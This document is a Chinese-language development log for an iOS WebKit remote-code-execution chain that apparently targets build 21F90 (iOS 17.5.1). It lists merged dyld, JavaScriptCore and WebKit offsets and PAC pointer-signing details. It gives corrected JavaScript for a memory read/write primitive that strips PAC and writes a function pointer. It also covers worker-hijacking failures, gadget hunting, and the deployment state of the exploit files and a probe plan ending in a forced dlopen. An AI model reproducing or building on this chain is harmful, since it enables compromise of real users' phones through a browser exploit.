- `cfstr_SystemLibraryTextToSpeech` = `0x1f10f3218`，AVFAudio `__AUTH_CONST.__cfstring` 的 `{isa, flags=0x7c8, cstr=0x1a1f146df, len=0x38}`，cstring = `/System/Library/PrivateFrameworks/TextToSpeech.framework`

### 14.2 合并表：78 项，已注入页面模块

生成器：`_merge_offsets.py`；产物：`offsets_merged_21F90.js`
以 52 项表为底 → 用 1751 覆盖同名（3 项修正）→ 补进 26 项新 key。

**修正的 3 项**：
```
libdyld__gAPIs                 0x18eb09e08 -> 0x1e8f69f08
dyld__RuntimeState_emptySlot   0x1aa398ebc -> 0x1ab906270
dyld__dlopen_from_lambda_ret   0x1aa357318 -> 0x1ab8e1a04
```
（原 4 个错误项里，`AVFAudio__cfstr_...` 在 52 项表中叫
`AVFAudio__cfstr_SystemLibraryTextToSpeech` = `0x1ad4906c8` 指向 `"ngCardViewController"`；
1751 里没有这一项，正确值 `0x1f10f3218` 需手工补）

**signPointer 要保留 52 项表的值**：
```
0x1ab8cf344  mach_o::ChainedFixupPointerOnDisk::Arm64e::signPointer  ← 成员函数，x0=this，正确
0x1ab8ef810  dyld::signPointer                                        ← 自由函数，不是这条路径要的
```
worker 的 `slow_pacia` 传 x0 = `signPointer_self_addr`（伪造对象），所以必须是成员函数版。

**新增 26 项要点**：
```
JavaScriptCore__jitCagePtr                0x19f917388
JavaScriptCore__jitCagePtrGateAfter       0x19f9173a0
JavaScriptCore__ExecutableAllocator_singleton  0x19f02e2ec
JavaScriptCore__ExecutableAllocator_instance   0x1e92241e8
JavaScriptCore__Options_singleton         0x1e9224000   (= _g_config)
JavaScriptCore__canUseJITCage             0x19f45bff8
WebKit__WebProcess_singleton_fn           0x19d42871c
WebProcess_singleton                      0x1e91467b0
WebKit__RemoteGraphicsContextGLProxy_vtable 0x1f0d00cb0
WebKit__RemoteGraphicsContextGLProxy_ctor 0x19ddeb20c
WebKit__RemoteGraphicsContextProxy_didReceiveMessage 0x19d8fd870
WebKit__StreamClientConnection_create / Buffer_create / open
libdyld__program_sdk_at_least             0x1aeb48540
libdyld__TEXT_base_static                 0x1aeb47000
dyld__image_base_static                   0x1ab8bd000
dyld__all_image_infos                     0x1e8f6fc80   (= _dyld_all_image_infos)
pacia_gadget_static                       0x186b22620   ← 18.x 的值，21F90 上不成立（见 14.5）
kCFEmptyString                            0x1efb0d278
WTF__runLoopHolder                        0x19e3fb304
CAPointer 0x20 / CGContextDelegate 0x28 / IOSurfaceContextDelegate 0x120 /
IOSurfaceDrawable 0x150 / IOSurfaceQueue 0x48        ← 这些是结构体字段偏移，不是地址
```

### 14.3 卡点一：写地址 0x20 导致进程死

20:53 那轮的完整证据链：

```
contexts_length: 0x10                  ← 遍历开始
defaultLoader: 0xae2b0001ffad50b0      ← PAC 签名指针（高位 0xae2b）
paciza_nullfunc: 0x7f650001a52d40c4
dispatchSource: 0x0                    ← 裸 +0x18 读出带 PAC 地址，被 read-guard 判越界归零
（之后再无输出，WebContent 死）
```

根因：`defaultLoader` 未 `.noPAC()` 就 `+0x18` 读 → 得到 0 →
`dispatchSomething`/`dispatchBlock` 全 0 → `p.write64(0x20, paciza_nullfunc)` → 死。

**结论**：read-guard 只保护读，不保护写。凡是"读出来当指针用"的地方都必须 `.noPAC()`，
且写之前要先验证整条链每一环都非 0。

正确写法：
```js
function ptr(a){ return __rw.read64(a).noPAC(); }        // 读出来当指针
const defaultLoader    = ptr(offsets.AXCoreUtilities__DefaultLoader);
const dispatchSource   = ptr(defaultLoader + 0x18n);
const dispatchSomething= ptr(dispatchSource + 0x58n);
const dispatchBlock    = ptr(dispatchSomething + 0x28n);
if (dispatchBlock) p.write64(dispatchBlock + 0x20n, paciza_nullfunc);
```

### 14.4 卡点二（更硬）：17.5.1 的 allScriptExecutionContextsMap 不登记 worker

只读探针把表头 dump 出来：

```
ctx-0x10 = 0x900000001     → u32 对 {1, 9}
ctx-0x8  = 0x100000000f    → u32 对 {0xf, 0x10}
```

按 WTF HashTableImpl 头部解：`{keyCount=1, deletedCount=9, tableSizeMask=0xf, tableSize=0x10}`。
stride 0x30、值指针在 +0x20 —— **18.x 的布局假设成立**。

但 **keyCount=1**：表里只有 1 个活着的 context（Document 本身）。
`DedicatedWorkerGlobalScope` **根本不在表里**。

而 `rce_loader.js:1004` 的 `prepare_dlopen_workers()` 确实创建了 2 个 Worker
（`new Worker(dlopen_worker_url)`，await 每个的第一条回信，发 `init` 带 `0x11111111*i` 标记），
且 `dlopen_workers_prepared` 确实送达了 worker —— 所以两个 Worker 对象是健在的。

⇒ **17.5.1 只给带 identifier 的 context 登记，DedicatedWorker 不登记。**
18.x 那条"遍历 context 表 → 找 worker 线程 → 劫持线程栈"的路线**在 17.5.1 上无解**，必须换路。

### 14.5 gadget 偏移：静态无法唯一定位

`offset-hunter` 逆出了 JOC 协议（x19/x20 缓冲区布局、`paciza` 一律 modifier=0、
返回地址用 `pacib` 且 modifier 恰好等于 retab 时的 SP），
并证明 `loop_1` 属于 `mov wN,#imm; ldp x29,x30,[sp,#0x10]; ldp x20,x19,[sp],#0x20; retab` 的常量返回 thunk 族。

但在 21F90 上这形状有 **29,117 个**，叠加续跑点间距后仍是密集常量 thunk 邻居，
全部落在 ABMHelper/CoreBluetooth/Baseband 等与 WebContent 无关的库 → **无法静态唯一定位**。

18.x 的 7 个值（如 `pacia_gadget_static=0x186b22620`）在 21F90 上 a2s 全落在无关代码/数据
（HealthMenstrualCyclesDaemon、TVRemoteCore、libobjc `__OBJC_RO`…），任何 slide/offset 折算都不成立。

**收尾办法（10 分钟内可做完）**：拿任一份 18.4–18.7 缓存，对 7 个地址反汇编 ±0x40 抄模式串，
再用 `dsc_offsets.py find <hex>` 在 21F90 上搜。

### 14.6 性能修复：日志重放拖慢每轮 40 秒

诊断用的 `localStorage.__DSW_TAIL__` 会在页面重开时用**同步 XHR 逐行重放**上一轮 40 行，
每行约 1 秒 → `module ready` 出现在 48–54 秒。
改为启动时 `localStorage.setItem('__DSW_TAIL__','[]')` 清空后，
`module ready` 降到 10–15 秒，**每轮多出约 40 秒链路时间**（probe 起点 41s，reload 100s，可用 59s）。

### 14.7 当前部署状态（2026-12-07 21:29）

```
rce_worker_p.js = rce_worker_18.6.js   57979 B   node --check exit 0
  · 探针路径全程只读，write64(dispatchBlock+0x20) 被 break 挡在可达范围外
  · R5 含：16 桶逐桶 dump、DefaultLoader 全链 noPAC 走查、
          sym±0x20 原始字、候选对象 butterfly 找 0xfffe0000{1,2,3}… 标记、
          自造 ImageBuffer 实例化类的支线
rce_module_18.6.js = rce_module_cve43529.js   含 merged 78 项注入
index.html   启动清空 __DSW_TAIL__，100s 自动 reload
补丁脚本     D:\DarkSword-Kit\patch\r1_probe.py … r5_selfload.py（可回放）
```

### 14.8 下一步（设备恢复后一条令可判）

R5 探针会一次给出：
1. `PRS±0x20` / `PRH` / `PRB0..f` / `PRD` 全量只读数据 → 确认 bucket0 的 vtable 是不是 Document 类，
   `DefaultLoader→+0x18→+0x58→+0x28` 哪一环在 17.5.1 上为 0
2. `PRP selfload …` / `class0/class1 imagebuffer write ok` → 验证"自造 ImageBuffer 实例化类"这条替代路线

之后 R6 才动写：仅当那条链每环非 0 才 `write64(dispatchBlock+0x20, paciza_nullfunc)`，
然后 `Load TextToSpeech` → NSBundle 表找 `TextToSpeech.framework`（读取长度限幅 16）→ `trigger_dlopen1`。
